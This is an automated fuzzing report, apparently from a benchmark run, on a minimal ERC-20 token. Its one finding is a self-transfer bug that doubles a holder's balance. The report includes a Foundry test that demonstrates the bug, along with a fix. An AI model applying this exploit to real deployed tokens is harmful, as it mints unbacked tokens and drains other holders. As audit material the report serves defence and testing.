# Ultrafuzz report

| Issue id | Title |
| --- | --- |
| H-01 | [[H-01] - Self-transfer credits the sender twice and inflates balances](#h-01---self-transfer-credits-the-sender-twice-and-inflates-balances) |

The report contains 1 issues, with severity distribution 1 high, 0 medium, and 0 low.

Ultrafuzz is an automated smart-contract fuzzing campaign assistant. Issues below are machine-generated findings that must be manually validated. This report is not a security review and does not guarantee the protocol is secure.

## Run summary

- Run ID: `ctfbench-case-01-ultrafuzz`
- Repository: `unavailable`
- Commit: `unavailable`
- Elapsed time: `~0m 41s (share of a 7m 38s single-session run over 11 cases)`
- Models used: `Claude (Kiro workflow default model; the exact model version string is not exposed inside the session)`
- Tokens used: `unavailable`
- Estimated spend: `unavailable`
- Audit profile: `default (reduced, manually executed; see run.md)`

Target: `src/Contract.sol`, `SimpleToken`, a minimal ERC-20.

## [H-01] - Self-transfer credits the sender twice and inflates balances

Token holder can call `transfer` (or `transferFrom`) with `_to == _from` which leads to the holder's balance increasing by `_value` out of thin air. `_transfer` caches `balance_from` and `balance_to` before writing; when both addresses are the same, the second write `balanceOf[_to] = balance_to + _value` overwrites the debit with the stale pre-transfer balance plus `_value`. Repeating the call doubles the balance each time while `totalSupply` is unchanged, so the holder can mint unbounded tokens and sell them against other holders.

### Severity

- **Impact**: High: Unbacked tokens are created at will, diluting every holder and draining any market or pool that prices the token.
- **Likelihood**: High: Any token holder can trigger it through the public `transfer` with no preconditions beyond a non-zero balance.
- **Source nodes**: `goal-roaming`, `dynamic:threat:accounting:balance-conservation`, `externalized-state-accounting`

### Proof of Concept

1. Holder owns 100 tokens.
2. Holder calls `transfer(holder, 100e18)`.
3. Holder's balance is now 200 tokens while `totalSupply` is unchanged; ten repetitions give 102400 tokens.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "target/Contract.sol";

contract SelfTransferTest is Test {
    SimpleToken token;
    address holder = address(0xA11CE);

    function setUp() public {
        token = new SimpleToken("T", "T", 18, 1000e18);
        token.transfer(holder, 100e18);
    }

    function test_selfTransferMintsTokens() public {
        vm.prank(holder);
        token.transfer(holder, 100e18);
        assertEq(token.balanceOf(holder), 200e18, "self transfer doubled balance");
        assertEq(token.totalSupply(), 1000e18, "totalSupply unchanged");
        // sum of balances now exceeds totalSupply
        assertGt(token.balanceOf(holder) + token.balanceOf(address(this)), token.totalSupply());
    }

    function test_selfTransferFromRepeatable() public {
        vm.startPrank(holder);
        for (uint256 i = 0; i < 10; i++) {
            token.transfer(holder, token.balanceOf(holder));
        }
        vm.stopPrank();
        assertEq(token.balanceOf(holder), 100e18 * 1024);
    }
}
```

### Remediation

In `_transfer`, update `balanceOf[_from]` and `balanceOf[_to]` in place (`balanceOf[_from] -= _value; balanceOf[_to] += _value;`) instead of writing back cached `balance_from` and `balance_to`, or return early when `_from == _to`.

## Property implementation coverage

`unavailable` (stateful invariant pipeline not run in this reduced mode).

## Goal search coverage

Threat goals and class goals were derived per case from the threat model; see the source nodes on each issue.

## Non-production outcomes

| Outcome | Classification | Reason |
| --- | --- | --- |
| `approve` allowance-change front-running | `false-positive` | Approve front-run races are excluded as not valid vulnerabilities by the severity rules. |
